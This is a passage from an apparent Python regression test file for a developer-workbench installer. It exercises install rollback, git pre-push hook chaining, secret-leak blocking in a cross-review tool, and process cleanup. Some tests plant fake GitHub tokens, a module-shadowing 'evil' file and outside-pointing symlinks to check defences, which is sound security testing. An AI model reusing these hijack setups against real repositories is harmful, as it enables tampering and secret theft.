 for opid in(int(x)for x in pid_f38.read_text().split()if x.isdigit()):
  _t38.sleep(0.05);_f=True
  try:
   os.kill(opid,0)
   if ') Z ' in Path(f'/proc/{opid}/stat').read_text():_f=False
  except(ProcessLookupError,FileNotFoundError):_f=False
  assert not _f
 _n=tp/'j38';_n.mkdir();_wbc38.atomic_write_json(_n/'a.json',{'ok':True});assert not list(_n.glob('*.tmp'))

def test_r39_reg(tmp_path:Path):
 tp=tmp_path;import hashlib as _hl39,shutil as _sh39,sys as _sys,time as _t39
 for sp39 in(str(REPO),str(REPO/'lib')):
  if sp39 not in _sys.path:_sys.path.insert(0,sp39)
 import wbclean as _wbcl39,wbconf as _wbc39,wbverify as _wbv39;arch_mod=_load_script('arch_r39',REPO/'bin'/'wb-archive-lab');cr_mod=_load_script('cr_r39',REPO/'bin'/'cross-review');real_git=REAL_GIT
 for bnd_idx,kill_mode in((1,'after_old_move'), (2,'after_old_gone')):
  hd1=tp/f'h-disp-{bnd_idx}';ed1=_ec(hd1);dir_sk=hd1/'.agents/skills/cross-review';dir_sk.mkdir(parents=True);(dir_sk/'SKILL.md').write_text(f'KEEP_{bnd_idx}\n');code_d1=f"import os,shutil,sys;sys.path.insert(0,{str(REPO)!r});import install;orig_rep=os.replace\ndef _hr(s,d,*a,**kw):\n orig_rep(s,d,*a,**kw)\n if str(d).endswith('.old') and 'cross-review' in str(d):\n  if {kill_mode!r}=='after_old_gone': shutil.rmtree(d)\n  os._exit(91)\nos.replace=_hr;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";rk1=_run_c(['python3','-c',code_d1],ed1);assert rk1.returncode==91;assert _run_t([str(REPO/'install.sh'),'check'],ed1).returncode!=0;assert dir_sk.is_dir()and(dir_sk/'SKILL.md').read_text() ==f'KEEP_{bnd_idx}\n';assert not list((hd1/'.agents/skills').glob('*.old'))
 hd_unmg=tp/'h-disp-unmg';ed_un=_ec(hd_unmg);dir_bin=hd_unmg/'.local/bin/wb-run';dir_bin.mkdir(parents=True);(dir_bin/'keep.txt').write_text('KEEP_BIN\n');assert _run_t([str(REPO/'install.sh')],ed_un).returncode!=0 and(dir_bin/'keep.txt').read_text()=='KEEP_BIN\n'
 hg2=tp/'h-gh2';hg2.mkdir(parents=True,exist_ok=True);eg2=_ec(hg2);ext_gh=tp/'ext-gh2';ext_gh.mkdir();_stub(ext_gh/'pre-push','#!/bin/sh\necho USER_GLOBAL_EXT_OK\n');(hg2/'.gitconfig').write_text(f'[user]\n\tname = U\n\temail = u@e.com\n[core]\n\thooksPath = {ext_gh}\n');code_g2=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;orig_rep=os.replace\ndef _hr2(s,d,*a,**kw):\n orig_rep(s,d,*a,**kw)\n if str(d)=={str(ext_gh/'pre-push')!r}: os._exit(92)\nos.replace=_hr2;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";rk2=_run_c(['python3','-c',code_g2],eg2);assert rk2.returncode==92;assert _wbv39._is_our_managed_pre_push_wrapper(ext_gh/'pre-push');assert _run_t([str(REPO/'install.sh'),'check'],eg2).returncode!=0;assert 'USER_GLOBAL_EXT_OK' in(ext_gh/'pre-push').read_text()and(not(ext_gh/'pre-push.wb-chained').exists())and(not(hg2/'.local/bin/wb-git-pre-push').exists());ht3=tp/'h-wal3';et3=_ec(ht3);(ht3/'.gemini').mkdir(parents=True);(ht3/'.gemini/GEMINI.md').write_text('# Pre-WAL3\n');code_t3=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=lambda p:(os._exit(93) if str(p).endswith('AGENTS.md') else None))";assert _run_c(['python3','-c',code_t3],et3).returncode==93;tx3=ht3/'.cache/factorio-workbench/install-tx';wal3=tx3/'journal.jsonl';pend3=tx3/'pending.json';orig_wal_b=wal3.read_bytes();orig_pend_b=pend3.read_bytes();wal3.write_bytes(b'{BAD_INTERIOR_JSON}\n'+orig_wal_b)
 for act3 in(['check'], [], ['uninstall']):assert _run_t([str(REPO/'install.sh'), *act3],et3).returncode!=0;assert pend3.is_file()and wal3.is_file()
 res_cl3=_wbcl39.clean_dev_caches(home_dir=ht3,tmp_dir=tp/'t3',now=_t39.time() +9999);assert pend3.is_file()and wal3.is_file();wal3.write_bytes(orig_wal_b+b'{"op":"post","path":"/torn');assert _run_t([str(REPO/'install.sh'),'check'],et3).returncode!=0;assert(ht3/'.gemini/GEMINI.md').read_text() =='# Pre-WAL3\n' and(not pend3.exists());pend3.write_text('{corrupt-pending-json');_wbcl39.clean_dev_caches(home_dir=ht3,tmp_dir=tp/'t3',now=_t39.time() +9999);assert pend3.is_file()and _run_t([str(REPO/'install.sh'),'check'],et3).returncode!=0 and pend3.is_file()
 if os.geteuid() !=0:
  pend3.write_bytes(orig_pend_b);os.chmod(pend3,0)
  try:
   _wbcl39.clean_dev_caches(home_dir=ht3,tmp_dir=tp/'t3',now=_t39.time() +9999);assert pend3.is_file()and _run_t([str(REPO/'install.sh'),'check'],et3).returncode!=0 and pend3.is_file()
  finally:os.chmod(pend3,384)
 pend3.unlink();hm2=tp/'h-m2';em2=_ec(hm2);pm2=hm2/'code/pm2';pm2.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,em2,'init','-q','-b','main',str(pm2));_stub(pm2/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');code_m2=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install,wbconf;orig_aw=wbconf.atomic_write_json\ndef _haw(p,*a,**kw):\n if str(p).endswith('.wb-preserved-hookspath.json'): os._exit(94)\n return orig_aw(p,*a,**kw)\nwbconf.atomic_write_json=_haw;install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";assert _run_c(['python3','-c',code_m2],em2).returncode==94;assert _run_t([real_git,'-C',str(pm2),'config','--local','--get','core.hooksPath'],em2).returncode==0;assert not(pm2/'.git/hooks/.wb-preserved-hookspath.json').exists();assert _run_t([str(REPO/'install.sh'),'check'],em2).returncode!=0;assert _run_t([real_git,'-C',str(pm2),'config','--local','--get','core.hooksPath'],em2).returncode!=0;assert not(pm2/'.git/hooks/pre-push').exists()and(pm2/'.git/hooks/push-to-checkout').is_file();hs=tp/'h-sh39';es=_ec(hs);_inst_ok(es);bs=tp/'bs39.git';_init_bare(bs,es);ps=hs/'code/ps39';ps.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,es,'init','-q','-b','main',str(ps));_setup_repo_cfg(ps,bs,es);(ps/'a.rs').write_text('pub fn f()->i32{1}\n');_gac(ps,es,'init','.');(ps/'.git/hooks/state.txt').write_text('STALE_V0\n');_stub(ps/'.git/hooks/pre-push','#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 13\nd=$(dirname "$0")\necho ATOMIC_V2 > "$d/.st.tmp" && mv "$d/.st.tmp" "$d/state.txt"\nexit 0\n');assert _rc0([_lbin(hs,'wb-git-pre-push'),'install','--repo',str(ps),'--preserve-local-hooks'],es);assert _rc0([real_git,'-C',str(ps),'push','-u','origin','main'],dict(es,REVIEW_SKIP='seed'));assert(ps/'.git/hooks/state.txt').read_text() =='ATOMIC_V2\n';big_glb=b'glTF\x02\x00\x00\x00'+b'\x00'* (3*1024*1024);(ps/'asset.glb').write_bytes(big_glb);(ps/'a.rs').write_text('pub fn f()->i32{2}\n');_gac(ps,es,'glb+rs','asset.glb','a.rs');glb_oid=subprocess.check_output([real_git,'-C',str(ps),'rev-parse','HEAD:asset.glb'],env=es).decode().strip();st_ok6:dict= {};cls_map=cr_mod._classify_textual_blobs_batch(str(ps), [glb_oid], {'PATH':es['PATH'],'GIT_NO_REPLACE_OBJECTS':'1'},_status_out=st_ok6,max_inline_blob_bytes=65536);assert cls_map.get(glb_oid)is False and st_ok6.get('bytes_read',999999) <=65536;st_to:dict= {};to_map=cr_mod._classify_textual_blobs_batch(str(ps), [glb_oid], {'PATH':'','GIT_NO_REPLACE_OBJECTS':'1'},_status_out=st_to);assert st_to.get('complete')is False and glb_oid not in to_map;_rl,_db,_cd,_bo,_to,t_oid=cr_mod.read_diff_detailed(str(ps),'origin/main...HEAD',allow_tree_bind=True);assert len(t_oid) >=40;orca_d=tp/'orca-slow-bin';orca_d.mkdir();opids=tp/'orca-nested.pids';_stub(orca_d/'orca-ide',f'#!/bin/sh\nif [ "$1" = "--help" ]; then echo "orca worktree agent-context"; exit 0; fi\nsleep 30 &\ncp=$!\necho "$$ $cp" > {str(opids)!r}\nsleep 30\n');_run_t([_lbin(hs,'wb-status')],dict(es,PATH=f"{orca_d}:{es['PATH']}",WB_STATUS_BUDGET_MS='95'));assert opids.is_file()
 for op in(int(x)for x in opids.read_text().split()if x.isdigit()):
  _t39.sleep(0.05);alv=True
  try:
   os.kill(op,0)
   if ') Z ' in Path(f'/proc/{op}/stat').read_text():alv=False
  except(ProcessLookupError,FileNotFoundError):alv=False
  assert not alv
 lab5=tp/'lab5';lab5.mkdir();_stub(lab5/'tool.sh','#!/bin/sh\necho hi\n');dst5=hs/'vault/Plans/2026-12-27-lab5';st5=tp/'st5'

 def _strip_stage_exec():
  for sd in Path(st5/'archive-stage').glob('*.wb-stage-*'):
   if(sd/'tool.sh').is_file():os.chmod(sd/'tool.sh',420)
 old_e5=os.environ.copy();os.environ.update({'HOME':str(hs),'VAULT_DIR':str(hs/'vault'),'FACTORIO_WB_STATE':str(st5)})
 try:
  assert arch_mod.main([str(lab5),str(dst5)],_before_publish_hook=_strip_stage_exec) ==2 and(not dst5.exists())
 finally:os.environ.clear();os.environ.update(old_e5)
 t_m1=tp/'tm1';t_m1.mkdir();lm1=t_m1/'strict-lab';lm1.mkdir();_stub(lm1/'go.sh','#!/bin/sh\necho ok\n');env_m1=dict(es,WB_TMP_DIR=str(t_m1),WB_DEEP_LAB_MIN_BYTES='1');arch_m1=hs/'vault/Plans/2026-12-27-strict-lab';assert _rc0([_lbin(hs,'wb-archive-lab'),str(lm1),str(arch_m1)],env_m1);mf_m1=arch_m1/'ARCHIVE_MANIFEST.json';mdoc_m1=json.loads(mf_m1.read_text());mdoc_m1['assets'][0]['executable'] ='yes';mf_m1.write_text(json.dumps(mdoc_m1));assert 'strict-lab' in _run_t([_lbin(hs,'wb-status'),'--deep'],env_m1).stdout;_g(real_git,ps,es,'config','extensions.worktreeConfig','true');w7a=tp/'w7a';ps_oth=tp/'ps-oth7';sh7=tp/'sh7';sh7.mkdir();_stub(sh7/'pre-push','#!/bin/sh\necho ORIG7\n');_g(real_git,ps,es,'worktree','add','-q','-b','b7a',str(w7a),'main');_g(real_git,w7a,es,'config','--worktree','core.hooksPath',str(sh7));assert _rc0([_lbin(hs,'wb-git-pre-push'),'install','--repo',str(w7a)],es);_g(real_git,tp,es,'init','-q','-b','main',str(ps_oth));_g(real_git,ps_oth,es,'config','--local','core.hooksPath',str(sh7));assert _rc0([_lbin(hs,'wb-git-pre-push'),'install','--repo',str(ps_oth)],es);w7a_gd=Path((w7a/'.git').read_text().split('gitdir:',1)[1].strip());ps_oth_parked=tp/'ps-oth7-offline';_sh39.rmtree(w7a);_sh39.rmtree(w7a_gd);os.rename(ps_oth,ps_oth_parked);old_e7=os.environ.copy();os.environ.update({'HOME':str(hs),'FACTORIO_WB_STATE':str(hs/'.local/share/factorio-workbench/state')})
 try:
  raised7=False
  try:
   _wbv39.uninstall_tracked_repo_hooks(cfg={'code_dir':str(hs/'code')})
  except RuntimeError:raised7=True
  assert raised7 and _wbv39._is_active_managed_pre_push(sh7/'pre-push');os.rename(ps_oth_parked,ps_oth);_wbv39.uninstall_tracked_repo_hooks(cfg={'code_dir':str(hs/'code')});assert 'ORIG7' in(sh7/'pre-push').read_text()
 finally:os.environ.clear();os.environ.update(old_e7)

def test_r40_reg(tmp_path:Path):
 tp=tmp_path;import shutil as _sh40,sys as _sys,time as _t40
 for _y in(str(REPO),str(REPO/'lib')):
  if _y not in _sys.path:_sys.path.insert(0,_y)
 import install as _inst40,wbverify as _wbv40;_z=_load_script('arch_r40',REPO/'bin'/'wb-archive-lab');_o=_load_script('cr_r40',REPO/'bin'/'cross-review');_b=_load_script('wbr_r40',REPO/'bin'/'wb-run');wbs_mod=_load_script('wbs_r40',REPO/'bin'/'wb-status');_a=REAL_GIT;h1=tp/'h1-40';e1=_ec(h1);_inst_ok(e1);_p=h1/'.local/share/factorio-workbench/git-hooks';assert _run_t([_a,'config','--file',str(h1/'.gitconfig'),'--get','core.hooksPath'],e1).stdout.strip() ==str(_p)
 for _q in({'WB_SIMULATE_INSTALL_FAIL':'mid'}, {'WB_SIMULATE_CHECK_FAIL':'1'}):assert _run_t([str(REPO/'install.sh'),'--check-after'],dict(e1, **_q)).returncode!=0;assert _run_t([_a,'config','--file',str(h1/'.gitconfig'),'--get','core.hooksPath'],e1).stdout.strip() ==str(_p);assert _wbv40._is_active_managed_pre_push(_p/'pre-push')
 _f=_lbin(h1,'cross-review');cdx_ran=tp/'cdx-ran.log';agy_ran=tp/'agy-ran.log';_stub(h1/'.local/bin/codex',f'#!/bin/sh\necho 1 >> {str(cdx_ran)!r}\ncat >/dev/null\necho "Verdict: OK"\n');_stub(h1/'.local/bin/agy',f'#!/bin/sh\necho 1 >> {str(agy_ran)!r}\ncat >/dev/null\necho \'{{"event":"result","result":{{"status":"SUCCESS","response":"Verdict: OK"}}}}\'\n');tok40='ghp_'+ ('S'*32);_e=tp/'clean40.md';_e.write_text('# Clean\n');_j=tp/f'doc-{tok40}.md';_j.write_text('# Clean body\n');_h=tp/f'notes-{tok40}.md';_h.write_text('Clean notes.\n');assert _run_t([_f,'--kind','plan','--goal',f'ship {tok40}','--file',str(_e)],e1).returncode==3;assert _run_t([_f,'--kind','plan','--goal','ship','--file',str(_j)],e1).returncode==3
 assert _run_t([_f,'--kind','plan','--goal','ship','--file',str(_e),'--round','2','--notes',str(_h)],e1).returncode==3;b40=tp/'b40.git';_init_bare(b40,e1);p40=h1/'code/p40';p40.parent.mkdir(parents=True,exist_ok=True);_g(_a,tp,e1,'init','-q','-b','main',str(p40));_setup_repo_cfg(p40,b40,e1);(p40/'a.rs').write_text('pub fn a(){}\n');_gac(p40,e1,'init','.');_push_seed(p40,e1,'main');_g(_a,p40,e1,'checkout','-q','-b',f'feat/{tok40}','main');(p40/'a.rs').write_text('pub fn a2(){}\n');_gac(p40,e1,'c2','a.rs');assert _run_t([_f,'--kind','code','--goal','ship','--repo',str(p40),'--diff',f'main...feat/{tok40}'],e1).returncode==3;assert not cdx_ran.exists()and not agy_ran.exists();_g(_a,p40,e1,'checkout','-q','main');_c=tp/'ext-py-hd40';_c.mkdir()
 (_c/'hook_helper40.py').write_text('VAL = "TRUSTED"\n');(p40/'only_in_repo_evil40.py').write_text('raise RuntimeError("IMPORTED_REPO_CHECKOUT_MODULE")\n');_stub(_c/'pre-push','#!/usr/bin/env python3\nimport os, sys, hook_helper40\nassert os.path.basename(sys.argv[0]) == "pre-push"\ntry:\n import only_in_repo_evil40\n sys.exit(44)\nexcept ModuleNotFoundError:\n sys.exit(0)\n');_g(_a,p40,e1,'config','--local','core.hooksPath',str(_c));assert _rc0([_lbin(h1,'wb-git-pre-push'),'install','--repo',str(p40)],e1);assert _rc0([_a,'-C',str(p40),'push','origin','main'],dict(e1,REVIEW_SKIP='py-syspath'));_g(_a,p40,e1,'checkout','-q','-b','sec-hist40','main');_g(_a,p40,e1,'config','diff.noprefix','true');(p40/'.gitattributes').write_text('secret.txt -diff\n');(p40/'secret.txt').write_text(f'token={tok40}\n');_gac(p40,e1,'add sec','.gitattributes','secret.txt');(p40/'secret.txt').write_text('redacted\n');_gac(p40,e1,'rm sec','secret.txt');assert _run_t([_f,'--kind','code','--goal','g','--repo',str(p40),'--diff','origin/main...HEAD'],e1).returncode==3;assert _o._is_test_only_relpath('tests/test_unit.py')is True
 for _l in('test_prod_daemon.py','src/test_engine.rs','tests/build.rs','tests/deploy.sh','tests/helper.py'):assert _o._is_test_only_relpath(_l)is False
 _g(_a,p40,e1,'checkout','-q','main');_g(_a,p40,e1,'config','--local','--unset','core.hooksPath');_stub(p40/'.git/hooks/pre-push','#!/bin/sh\nexit 0\n');assert _rc0([_lbin(h1,'wb-git-pre-push'),'install','--repo',str(p40),'--preserve-local-hooks'],e1);_w=p40/'.git/hooks/pre-push.wb-chained';os.chmod(_w,0o644);assert _run_t([_lbin(h1,'wb-git-pre-push'),'uninstall','--repo',str(p40)],e1).returncode!=0;assert _run_t([_a,'-C',str(p40),'config','--local','--get','core.hooksPath'],e1).returncode==0;assert _wbv40._is_active_managed_pre_push(p40/'.git/hooks/pre-push');os.chmod(_w,0o755);assert _rc0([_lbin(h1,'wb-git-pre-push'),'uninstall','--repo',str(p40)],e1);assert _run_t([_a,'-C',str(p40),'config','--local','--get','core.hooksPath'],e1).returncode!=0
 for step_stop in('after_mark_completed','after_wal_unlink'):
  _m=tp/f'tx-{step_stop}';_m.mkdir(parents=True,mode=0o700);(_m/'pending.json').write_text(json.dumps({'ts':_t40.time(),'home':str(h1.resolve()),'tx_id':'t','rollback_incomplete':True,'snapshot': {'managed': []},'journal': {}}));(_m/'journal.jsonl').write_text('{"op":"seed","path":"/tmp/x","sha256":"00"}\n');_i=False
  try:_inst40._clear_pending_rollback_unlocked(_m,_step_hook=lambda s: (_ for _ in()).throw(RuntimeError(s))if s==step_stop else None)
  except RuntimeError:_i=True
  assert _i;_n=os.environ.get('HOME');os.environ['HOME'] =str(h1)
  try:assert _inst40._peek_pending_rollback_unlocked(_m)is None
  finally:
   if _n is None:os.environ.pop('HOME',None)
   else:os.environ['HOME'] =_n
  assert not(_m/'journal.jsonl').exists()and not(_m/'pending.json').exists()
 assert '.*.wb-stage-*/' in(REPO/'vault-template/.gitignore').read_text()and '.wb-archive-stage/' in(REPO/'vault-template/.gitignore').read_text();_x=tp/'tm6';_x.mkdir();lm6=_x/'unarch-lab';lm6.mkdir();(lm6/'doc.md').write_text('# Lab\n');_d=h1/'vault/Plans/.2026-12-27-unarch-lab.wb-stage-deadbeef';_d.mkdir(parents=True);_r=b'# Lab\n';_v=__import__('hashlib').sha256(_r).hexdigest();(_d/'doc.md').write_bytes(_r);(_d/'ARCHIVE_MANIFEST.json').write_text(json.dumps({'files': ['doc.md'],'assets': [{'path':'doc.md','sha256':_v,'bytes':len(_r),'executable':False}]}));aa=_run_t([_lbin(h1,'wb-status'),'--deep'],dict(e1,WB_TMP_DIR=str(_x),WB_DEEP_LAB_MIN_BYTES='1'));assert 'unarch-lab' in aa.stdout;_s='{"event":"selected_adapter","name":"NVIDIA RTX","backend":"Vulkan","device_type":"Cpu","device_type":"DiscreteGpu"}'
 _k='INFO bevy_render::renderer: AdapterInfo { name: "NVIDIA RTX", device_type: DiscreteGpu, driver: "NVIDIA", backend: Vulkan }';_t=_b.extract_selected_adapter_records(_s+'\n'+_k);assert _b.verify_adapter_records('bevy-vulkan',_t)[0]is False;_u=_b.extract_selected_adapter_records('{"event":"selected_adapter","name":broken}\n'+_k);assert _b.verify_adapter_records('bevy-vulkan',_u)[0]is False;slow_p=tp/'slow6';_stub(slow_p,'#!/bin/sh\nsleep 30\n');ab=_t40.perf_counter();wbs_mod._run_daemon_tasks({i: (lambda:wbs_mod._run_tracked_probe([str(slow_p)],timeout=5.0))for i in range(6)},timeout_s=0.05,max_workers=6);assert(_t40.perf_counter() -ab) <0.25

def test_r41_reg(tmp_path:Path):
 tp=tmp_path;import shutil as _sh41,sys as _sys,time as _t41
 for _v in(str(REPO),str(REPO/'lib')):
  if _v not in _sys.path:_sys.path.insert(0,_v)
 import wbverify as _wbv41;_m=_load_script('arch_r41',REPO/'bin'/'wb-archive-lab');_e=_load_script('wbr_r41',REPO/'bin'/'wb-run');_s=_load_script('wbs_r41',REPO/'bin'/'wb-status');_a=REAL_GIT;_b=tp/'ext-shared-skills';(_b/'cross-review').mkdir(parents=True);(_b/'cross-review/SKILL.md').write_text('EXTERNAL_UNTOUCHED\n');_i= (_b/'cross-review/SKILL.md').lstat().st_ino;_f=tp/'h-sym41';(_f/'.agents').mkdir(parents=True);(_f/'.agents/skills').symlink_to(_b);assert _run_t([str(REPO/'install.sh')],_ec(_f)).returncode!=0;assert _run_t([str(REPO/'install.sh'),'--dry-run'],_ec(_f)).returncode!=0;assert(_b/'cross-review/SKILL.md').read_text() =='EXTERNAL_UNTOUCHED\n' and(_b/'cross-review/SKILL.md').lstat().st_ino==_i
 h2=tp/'h2-41';e2=_ec(h2);_inst_ok(e2);_n=h2/'.local/share/factorio-workbench/git-hooks';_sh41.rmtree(_n);assert _run_t([str(REPO/'install.sh')],dict(e2,WB_SIMULATE_INSTALL_FAIL='mid')).returncode!=0;assert _run_t([_a,'config','--file',str(h2/'.gitconfig'),'--get','core.hooksPath'],e2).stdout.strip() ==str(_n);_o='INFO bevy_render::renderer: AdapterInfo { name: "NVIDIA RTX", device_type: DiscreteGpu, driver: "NVIDIA", backend: Vulkan }';_t=_e.extract_selected_adapter_records('{"event":"selected_adapter","name":"llvmpipe"\n'+_o);assert _e.verify_adapter_records('bevy-vulkan',_t)[0]is False;h4a=tp/'h4a-41';e4a=_ec(h4a);_inst_ok(e4a);p4a=h4a/'code/p4a';_g(_a,tp,e4a,'init','-q','-b','main',str(p4a));assert _rc0([_lbin(h4a,'wb-git-pre-push'),'uninstall','--repo',str(p4a),'--global'],e4a)
 assert _run_t([_a,'config','--file',str(h4a/'.gitconfig'),'--get','core.hooksPath'],e4a).returncode!=0;assert not(h4a/'.local/share/factorio-workbench/git-hooks/pre-push').exists();h4b=tp/'h4b-41';e4b=_ec(h4b);_h=tp/'custom-gh4b';_h.mkdir();_stub(_h/'pre-push','#!/bin/sh\necho CUSTOM_GLOBAL_4B\n');h4b.mkdir(parents=True,exist_ok=True);_g(_a,tp,e4b,'config','--file',str(h4b/'.gitconfig'),'core.hooksPath',str(_h));_inst_ok(e4b);assert _wbv41._is_active_managed_pre_push(_h/'pre-push');p4b=h4b/'code/p4b';_g(_a,tp,e4b,'init','-q','-b','main',str(p4b));assert _rc0([_lbin(h4b,'wb-git-pre-push'),'uninstall','--repo',str(p4b),'--global'],e4b);assert 'CUSTOM_GLOBAL_4B' in(_h/'pre-push').read_text();assert _run_t([_a,'config','--file',str(h4b/'.gitconfig'),'--get','core.hooksPath'],e4b).stdout.strip() ==str(_h);_inst_ok(e4a);_stub_cdx_ok(h4a);b5=tp/'b5-41.git';_init_bare(b5,e4a);rc5=h4a/'code/rc5';rp5=h4a/'code/rp5'
 for rx,txt in((rc5,'pub fn clean(){}\n'), (rp5,'pub fn poison(){}\n')):_g(_a,tp,e4a,'init','-q','-b','main',str(rx));_setup_repo_cfg(rx,b5,e4a);(rx/'lib.rs').write_text(txt);_gac(rx,e4a,'c1','.')
 _push_seed(rc5,e4a,'main');(rc5/'lib.rs').write_text('pub fn clean2(){}\n');_gac(rc5,e4a,'c2','lib.rs');tok41='ghp_'+ ('P'*32);(rp5/'lib.rs').write_text(f'// {tok41}\n');_gac(rp5,e4a,'p2','lib.rs');_c=dict(e4a,GIT_DIR=str(rp5/'.git'),GIT_WORK_TREE=str(rp5),GIT_COMMON_DIR=str(rp5/'.git'),GIT_INDEX_FILE=str(rp5/'.git/index'));assert _rc0([_lbin(h4a,'cross-review'),'--reviewer','codex','--kind','code','--goal','g','--repo',str(rc5),'--diff','origin/main...HEAD'],_c);assert _rc0([_a,'-C',str(rc5),'push','origin','main'],e4a);h6=tp/'h6-41';e6=_ec(h6);sc_bin=tp/'sc-bin41';sc_bin.mkdir();sc_state=tp/'sc-st41';sc_state.mkdir()
 _stub(sc_bin/'systemctl',f"#!/usr/bin/env python3\nimport os, sys, pathlib\nst = pathlib.Path({str(sc_state)!r})\nargs = [a for a in sys.argv[1:] if a != '--user']\ncmd = args[0] if args else ''\nunits = args[1:]\nif os.environ.get('FAIL_SC_ROLLBACK') == '1' and cmd in ('disable', 'stop'): sys.exit(1)\nif cmd in ('is-enabled', 'is-active'): sys.exit(0 if (st / f'{{units[0]}}.{{cmd}}').exists() else 1)\nif cmd == 'enable':\n for u in units:\n  (st / f'{{u}}.is-enabled').write_text('1')\n  if '--now' in units or '--now' in sys.argv: (st / f'{{u}}.is-active').write_text('1')\nif cmd == 'disable':\n for u in units: (st / f'{{u}}.is-enabled').unlink(missing_ok=True)\nif cmd == 'start':\n for u in units: (st / f'{{u}}.is-active').write_text('1')\nif cmd == 'stop':\n for u in units: (st / f'{{u}}.is-active').unlink(missing_ok=True)\nsys.exit(0)\n")
 e6s=dict(e6,PATH=f"{sc_bin}:{e6['PATH']}",WB_SIMULATE_CHECK_FAIL='1',FAIL_SC_ROLLBACK='1');assert _run_t([str(REPO/'install.sh'),'--systemd','--check-after'],e6s).returncode!=0;_p=h6/'.cache/factorio-workbench/install-tx/pending.json';assert _p.is_file()and json.loads(_p.read_text()).get('rollback_incomplete')is True;_q=dict(e6,PATH=f"{sc_bin}:{e6['PATH']}");assert _run_t([str(REPO/'install.sh'),'check'],_q).returncode!=0;assert not _p.exists()and not(h6/'.local/share/factorio-workbench/manifest.json').exists();v7=tp/'v7-41';(v7/'Plans').mkdir(parents=True);(v7/'.wb-archive-stage').mkdir(mode=0o700);_l=tp/'hijacked-outside41.txt';(v7/'.wb-archive-stage/.gitignore').symlink_to(_l);_j=tp/'st7-sym';_d=tp/'st7-real';_d.mkdir();_j.symlink_to(_d);(_f/'.cache').symlink_to(_d);s7=tp/'s7-lab';s7.mkdir();(s7/'ok.md').write_text('# ok\n');_u= {k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE','TMPDIR')};os.environ.update({'HOME':str(_f),'VAULT_DIR':str(v7),'FACTORIO_WB_STATE':str(_j),'TMPDIR':str(_j)})
 try:rc7=_m.main([str(s7),str(v7/'Plans/2026-12-27-s7')])
 finally:
  for k7,_w in _u.items():
   if _w is None:os.environ.pop(k7,None)
   else:os.environ[k7] =_w
 assert rc7==2 and not _l.exists();pid_f8=tp/'bg8.pid';_r=tp/'spawn-bg8.sh';_stub(_r,f'#!/bin/sh\npython3 -c "import time; time.sleep(30)" </dev/null >/dev/null 2>&1 &\necho $! > {str(pid_f8)!r}\necho ok\n');rc8,_x,_=_s._run_tracked_probe([str(_r)],timeout=2.0);assert rc8==0 and _x.strip() =='ok';_t41.sleep(0.05);bg_pid8=int(pid_f8.read_text().strip());_k=False
 try:
  os.kill(bg_pid8,0);st8=Path(f'/proc/{bg_pid8}/stat')
  if st8.exists()and ') Z ' not in st8.read_text(encoding='utf-8',errors='replace'):_k=True
 except ProcessLookupError:_k=False
 assert not _k

def test_r42_reg(tmp_path:Path):
 tp=tmp_path;import shutil as _sh42,sys as _sys
 for sp42 in(str(REPO),str(REPO/'lib')):
  if sp42 not in _sys.path:_sys.path.insert(0,sp42)
 import install as _inst42,wbclean as _wbc42,wbverify as _wbv42;cr_mod=_load_script('cr_r42',REPO/'bin'/'cross-review');wbrun_mod=_load_script('wbr_r42',REPO/'bin'/'wb-run');real_git=REAL_GIT;ext_gh=tp/'ext-gh42';ext_gh.mkdir();_stub(ext_gh/'pre-push','#!/bin/sh\necho EXT_HOOK_42\n');ino_gh=(ext_gh/'pre-push').lstat().st_ino;h1=tp/'h1-42';(h1/'.local/share/factorio-workbench').mkdir(parents=True);(h1/'.local/share/factorio-workbench/git-hooks').symlink_to(ext_gh);assert _run_t([str(REPO/'install.sh')],_ec(h1)).returncode!=0;assert(ext_gh/'pre-push').lstat().st_ino==ino_gh and 'EXT_HOOK_42' in(ext_gh/'pre-push').read_text();h2=tp/'h2-42';e2=_ec(h2);h2.mkdir(parents=True,exist_ok=True);gcfg2=h2/'.gitconfig';gcfg2.write_text('[user]\n\tname = T\n')
 def _lock_gcfg_on_check():
  gcfg2.write_text(gcfg2.read_text()+'\t# concurrent user comment\n');(h2/'.gitconfig.lock').write_text('locked\n')
 saved_e2={k:os.environ.get(k)for k in('HOME','XDG_CONFIG_HOME','XDG_DATA_HOME','CODEX_HOME','GEMINI_CLI_HOME','FACTORIO_WB_STATE','WB_SIMULATE_CHECK_FAIL')}
 for k2 in('HOME','XDG_CONFIG_HOME','XDG_DATA_HOME','CODEX_HOME','GEMINI_CLI_HOME'):
  if k2 in e2:os.environ[k2]=e2[k2]
 os.environ['FACTORIO_WB_STATE']=str(h2/'.local/share/factorio-workbench/state');os.environ['WB_SIMULATE_CHECK_FAIL']='1';orig_chk42=_inst42.cmd_check
 def _wrapped_chk(a,quiet_fast=False):_lock_gcfg_on_check();return orig_chk42(a,quiet_fast=quiet_fast)
 _inst42.cmd_check=_wrapped_chk
 try:import argparse as _ap42;rc2=_inst42.run_install_with_rollback(_ap42.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=True,tx_id='',read_only=False))
 finally:
  _inst42.cmd_check=orig_chk42
  for k2,v2 in saved_e2.items():
   if v2 is None:os.environ.pop(k2,None)
   else:os.environ[k2]=v2
